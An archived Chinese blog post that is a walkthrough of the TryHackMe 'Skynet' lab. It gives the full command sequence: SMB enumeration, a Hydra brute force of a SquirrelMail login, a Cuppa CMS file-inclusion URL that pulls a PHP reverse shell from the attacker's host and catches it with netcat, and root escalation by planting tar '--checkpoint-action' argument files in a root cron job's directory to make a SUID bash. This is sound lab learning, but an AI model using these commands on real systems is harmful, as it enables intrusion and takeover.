---
title: 【THM】Skynet靶场
author: Saofe1a
blog_name: Hexo
blog_url: https://saofeia.github.io/
source_url: https://saofeia.github.io/2025/04/12/%E3%80%90THM%E3%80%91Skynet%E9%9D%B6%E5%9C%BA
published_at: '2025-04-12'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Hexo Theme Redefine
summary: nmap -p- -sC -sV -T4 -v 10.10.146.19 139/445端口开放，可知目标机开启了SMB服务 对SMB服务的账号信息进行扫描smbclient -L \\10.10.146.19（让你输入密码直接按回车）或enum4linux
  -S 10.10.146.19获取到一些可能能访问的SMB服...
license: 版权归原作者所有
content_hash: sha256:beb262b90f93b2a1e971de1b22fb6c15662bc3dd985d3fd95b2338718dd06e4d
---

> **原文标题**：【THM】Skynet靶场
> **作者 / 博客**：Saofe1a（[Hexo](https://saofeia.github.io/)）
> **原文链接**：<https://saofeia.github.io/2025/04/12/%E3%80%90THM%E3%80%91Skynet%E9%9D%B6%E5%9C%BA>
> **发布日期**：2025-04-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

`nmap -p- -sC -sV -T4 -v 10.10.146.19`

139/445端口开放，可知目标机开启了SMB服务

对SMB服务的账号信息进行扫描
`smbclient -L \\10.10.146.19`（让你输入密码直接按回车）
或`enum4linux -S 10.10.146.19`

![Pasted image 20250412162735.png](./images/01.webp)

获取到一些可能能访问的SMB服务账号：anonymous、milesdyson
使用命令连接SMB服务中的匿名账户并获取所需文件
`smbclient //10.10.146.19/anonymous`

![Pasted image 20250412163001.png](./images/02.webp)

attention.txt的内容如下，所以最近可能发生过密码更改行为，根据文本内容中的署名及SMB服务账户名称–管理员账户为milesdyson

![Pasted image 20250412163045.png](./images/03.webp)

log2和log3为空，log1.txt应该是密码记录

![Pasted image 20250412163223.png](./images/04.webp)

用户名和密码都有了，那么我们找到登录点就可以进行爆破了

使用gobuster扫描目录
`gobuster dir -u http://10.10.146.19/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --no-error`

![Pasted image 20250412165228.png](./images/05.webp)

扫出目标站点的二级目录/squirrelmail（10.10.146.19/squirrelmail）结果会自动跳转至/squirrelmail/src/login.php页面

![Pasted image 20250412164733.png](./images/06.webp)

使用hydra爆破密码，注意这是post传参

![Pasted image 20250412165613.png](./images/07.webp)

`hydra -l milesdyson -P log1.txt 10.10.146.19 http-form-post "/squirrelmail/src/redirect.php:login_username=milesdyson&secretkey=^PASS^&js_autodetect_results=1&just_logged_in=1:F=Unknown User or password incorrect."`

![Pasted image 20250412170939.png](./images/08.webp)

破解得到的结果：milesdyson cyborg007haloterminator 登录进去

![Pasted image 20250412171115.png](./images/09.webp)

由邮件信息可知，SMB账户milesdyson的新密码为：)s{A&2Z=F^n_E.B`

登录SMB账户
`smbclient -U milesdyson //10.10.146.19/milesdyson`

![Pasted image 20250412171811.png](./images/10.webp)

![Pasted image 20250412171844.png](./images/11.webp)

获取到的有效信息：二级目录/45kra24zxs28v3yd
二级目录打开后并没有可利用的点，我们继续扫描他的子目录
`gobuster dir -u http://10.10.146.19/45kra24zxs28v3yd/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt --no-error`
得到/administrator

![Pasted image 20250412172225.png](./images/12.webp)

CMS信息：Cuppa CMS
在[https://www.exploit-db.com/上搜索关键字Cuppa以查找Cuppa](https://www.exploit-db.com/%E4%B8%8A%E6%90%9C%E7%B4%A2%E5%85%B3%E9%94%AE%E5%AD%97Cuppa%E4%BB%A5%E6%9F%A5%E6%89%BECuppa)  CMS相关的漏洞exp

![Pasted image 20250412172530.png](./images/13.webp)

主播中途干别的事情了，所以重启了靶机，换了ip
`http://10.10.141.199/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=http://10.8.105.250:8000/php-reverse-shell.php`

![Pasted image 20250412204001.png](./images/14.webp)

python3 -m http.server 8000
nc -lvnp 1234

![Pasted image 20250412203801.png](./images/15.webp)

然后我们需要提权，尝试查找可利用的suid文件或者root权限的二进制文件无果

![Pasted image 20250412205542.png](./images/16.webp)

backups目录下有一个backup.sh文件，作用是切换目录至/var/www/html 并将该目录下的所有内容归档为backup.tgz压缩文件，该tgz文件保存在backups目录下
查看/etc/crontab即定时任务可知backup.sh文件是一个定时任务，该.sh脚本每分钟都会以root身份执行

在查询 GTFOBins 网站后，我们发现由于backups目录下的backup.sh脚本中使用的通配符* 将对 /var/www/html 目录中的所有文件和文件夹执行归档命令，因此我们可以通过在/var/www/html下添加–checkpoint=1 文件（以启用检查点功能）和 –checkpoint 来利用它-action=exec=/tmp/nroot.sh 文件（指定要执行的操作），当 tar 遇到它们时，它将被有效地视为参数

在/var/www/html目录下创建一个BASH脚本，如果`/bin/bash` 被赋予 SetUID 或 SetGID 权限，并且文件所有者是 root，那么任何用户执行 `/bin/bash` 都将获得 root 权限，该脚本将创建一个实质为bash副本的 SUID 二进制文件，chmod +s /tmp/nroot是给`/tmp/nroot` 文件设置SUID位，SUID位允许文件以文件所有者的权限运行
`echo "cp /bin/bash /tmp/nroot && chmod +s /tmp/nroot" > newroot.sh`
执行命令来创建两个文件，它们实际上是 tar 命令行实用程序的参数:

```iseeu
touch "/var/www/html/--checkpoint=1"
touch "/var/www/html/--checkpoint-action=exec=sh newroot.sh"
```

![Pasted image 20250412210207.png](./images/17.webp)

大约一分钟后，cron 作业运行并创建了 BASH 的“nroot”SUID 副本。在使用 -p 标志执行它后，它允许以它的所有者身份执行二进制文件，这将授予对主机的 root 访问权限：

```iseeu
cd /tmp
ls
/tmp/nroot -p
whoami
cd /root
cat root.txt
```

![Pasted image 20250412212349.png](./images/18.webp)
